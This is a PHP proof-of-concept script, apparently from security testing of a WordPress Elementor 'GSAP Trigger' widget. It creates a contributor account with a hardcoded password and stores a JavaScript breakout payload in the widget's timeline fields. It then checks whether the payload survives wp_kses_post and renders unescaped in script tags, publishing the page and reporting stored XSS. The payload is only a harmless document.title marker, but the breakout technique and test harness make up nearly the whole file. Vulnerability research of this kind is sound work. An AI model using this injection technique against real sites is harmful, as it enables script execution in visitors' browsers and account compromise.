<?php
/**
 * BW GSAP Trigger Stored XSS dynamic test
 * Tests whether a contributor can save XSS payload in Elementor widget data
 * and whether it renders unescaped in <script> tags.
 */

define('RT_BW_BASE', rtrim(str_replace('localhost:8080', 'host.docker.internal:8080', home_url()), '/'));

// 1. Create contributor
$contrib_login = 'rt_bw_gsap_contrib';
$contrib_pass  = 'ContribPw2026!';
$contrib = get_user_by('login', $contrib_login);
if (!$contrib) {
    $uid = wp_insert_user(array(
        'user_login' => $contrib_login,
        'user_pass'  => $contrib_pass,
        'user_email' => $contrib_login . '@example.test',
        'role'       => 'contributor',
    ));
    echo "[+] Created contributor id=$uid\n";
    $contrib = get_user_by('ID', $uid);
} else {
    echo "[*] Contributor exists id={$contrib->ID}\n";
}

// 2. XSS payload (no HTML tags — pure JS breakout)
$xss_payload_from = "opacity: 1,\n}); document.title='GSAP_XSS_FROM'; ({";
$xss_payload_to   = "opacity: 0,\n}); document.title='GSAP_XSS_TO'; ({";

// 3. Build Elementor data with GSAP Trigger widget
$elementor_data = array(
    array(
        'id' => 'rt_gsap_section',
        'elType' => 'section',
        'settings' => array(),
        'elements' => array(
            array(
                'id' => 'rt_gsap_column',
                'elType' => 'column',
                'settings' => array('_column_size' => 100),
                'elements' => array(
                    array(
                        'id' => 'rt_gsap_widget',
                        'elType' => 'widget',
                        'widgetType' => 'b_gsap_trigger',
                        'settings' => array(
                            'widget_type' => 'html',
                            'widget_html_code' => '<div class="bw-eg">Test GSAP content</div>',
                            'widget_html_js_gsap_timeline_scroll_trigger' => "trigger: \".bw-eg\",\nstart: \"top bottom\",\nend: \"top\",\ntoggleActions: \"restart none none reset\",",
                            'widget_html_js_tl_from' => $xss_payload_from,
                            'widget_html_js_tl_to'   => $xss_payload_to,
                        ),
                    ),
                ),
            ),
        ),
    ),
);

// 4a. Test admin save (baseline)
$admin_post_id = wp_insert_post(array(
    'post_title'  => 'RT BW GSAP XSS Test (admin)',
    'post_status' => 'publish',
    'post_type'   => 'page',
    'post_author' => 1,
));
update_post_meta($admin_post_id, '_elementor_edit_mode', 'builder');
update_post_meta($admin_post_id, '_elementor_version', '3.0.0');
update_post_meta($admin_post_id, '_elementor_data', wp_json_encode($elementor_data));
echo "[+] Admin page id=$admin_post_id\n";

// 4b. Test contributor save - simulate Elementor save as contributor
// First, set current user to contributor to test KSES
wp_set_current_user($contrib->ID);
echo "[*] Current user: " . wp_get_current_user()->user_login . " (can unfiltered_html: " . (current_user_can('unfiltered_html') ? 'YES' : 'NO') . ")\n";

// Create contributor post
$contrib_post_id = wp_insert_post(array(
    'post_title'  => 'RT BW GSAP XSS Test (contributor)',
    'post_status' => 'pending',
    'post_type'   => 'page',
    'post_author' => $contrib->ID,
));
update_post_meta($contrib_post_id, '_elementor_edit_mode', 'builder');
update_post_meta($contrib_post_id, '_elementor_version', '3.0.0');

// Simulate Elementor's save process with KSES applied
// Elementor calls wp_kses_post on the JSON data for non-admin users
$raw_json = wp_json_encode($elementor_data);
echo "[*] Raw JSON length: " . strlen($raw_json) . "\n";

// Apply the same KSES filter Elementor uses
$kses_json = wp_kses_post($raw_json);
echo "[*] KSES JSON length: " . strlen($kses_json) . "\n";

// Check if payload survived KSES
if (strpos($kses_json, 'GSAP_XSS_FROM') !== false) {
    echo "[+] KSES PASSED — XSS payload survived wp_kses_post()\n";
} else {
    echo "[-] KSES STRIPPED — payload removed\n";
}

// Check individual field
$kses_from = wp_kses_post($xss_payload_from);
echo "[*] KSES on payload_from: " . var_export($kses_from, true) . "\n";
$kses_to = wp_kses_post($xss_payload_to);
echo "[*] KSES on payload_to: " . var_export($kses_to, true) . "\n";

// Save with KSES-filtered data
update_post_meta($contrib_post_id, '_elementor_data', $kses_json);
echo "[+] Contributor page id=$contrib_post_id\n";

// Also publish the contributor page so we can view it
wp_update_post(array('ID' => $contrib_post_id, 'post_status' => 'publish'));

// 5. Fetch both pages and check for unescaped payload in rendered HTML
echo "\n--- RENDER CHECK ---\n";

// Admin page
$admin_url = str_replace('http://localhost:8080', 'http://host.docker.internal:8080', get_permalink($admin_post_id));
$admin_resp = wp_remote_get($admin_url, array('cookies' => array()));
$admin_html = wp_remote_retrieve_body($admin_resp);
$admin_status = wp_remote_retrieve_response_code($admin_resp);
echo "[*] Admin page HTTP $admin_status, length=" . strlen($admin_html) . "\n";

if (strpos($admin_html, 'GSAP_XSS_FROM') !== false) {
    echo "[+] ADMIN PAGE: XSS payload RENDERED in output\n";
    // Find the script context
    preg_match('/<script>[^<]*GSAP_XSS[^<]*<\/script>/s', $admin_html, $m);
    if ($m) echo "[+] Script context: " . substr($m[0], 0, 300) . "\n";
} else {
    echo "[-] ADMIN PAGE: Payload NOT in rendered output\n";
    // Check if gsap appears at all
    if (strpos($admin_html, 'gsap.timeline') !== false) {
        echo "[*] gsap.timeline IS in output (widget renders, but payload missing)\n";
    } else {
        echo "[*] gsap.timeline NOT in output (widget may not render — check GSAP option)\n";
    }
}

// Contributor page
$contrib_url = str_replace('http://localhost:8080', 'http://host.docker.internal:8080', get_permalink($contrib_post_id));
$contrib_resp = wp_remote_get($contrib_url, array('cookies' => array()));
$contrib_html = wp_remote_retrieve_body($contrib_resp);
$contrib_status = wp_remote_retrieve_response_code($contrib_resp);
echo "\n[*] Contributor page HTTP $contrib_status, length=" . strlen($contrib_html) . "\n";

if (strpos($contrib_html, 'GSAP_XSS_FROM') !== false) {
    echo "[+] CONTRIBUTOR PAGE: XSS payload RENDERED in output — STORED XSS CONFIRMED\n";
    preg_match('/<script>[^<]*GSAP_XSS[^<]*<\/script>/s', $contrib_html, $m2);
    if ($m2) echo "[+] Script context: " . substr($m2[0], 0, 300) . "\n";
} else {
    echo "[-] CONTRIBUTOR PAGE: Payload NOT in rendered output\n";
    if (strpos($contrib_html, 'gsap.timeline') !== false) {
        echo "[*] gsap.timeline IS in output (widget renders, but payload stripped)\n";
    } else {
        echo "[*] gsap.timeline NOT in output\n";
    }
}

// 6. Check what Elementor actually does on save (look for its sanitize method)
echo "\n--- ELEMENTOR KSES DEEP CHECK ---\n";
// Check if Elementor has its own KSES handler
if (class_exists('\\Elementor\\Plugin')) {
    echo "[*] Elementor loaded, version: " . ELEMENTOR_VERSION . "\n";
}
// Does contributor have unfiltered_html?
wp_set_current_user($contrib->ID);
echo "[*] Contributor unfiltered_html: " . (current_user_can('unfiltered_html') ? 'YES' : 'NO') . "\n";

// Now test via Elementor's actual save process if available
if (class_exists('\\Elementor\\DB')) {
    echo "[*] Elementor\\DB class exists\n";
}

// Store URLs for manual verification
echo "\n--- MANUAL CHECK URLS ---\n";
echo "Admin page: " . get_permalink($admin_post_id) . "\n";
echo "Contributor page: " . get_permalink($contrib_post_id) . "\n";
echo "Admin page ID: $admin_post_id\n";
echo "Contributor page ID: $contrib_post_id\n";
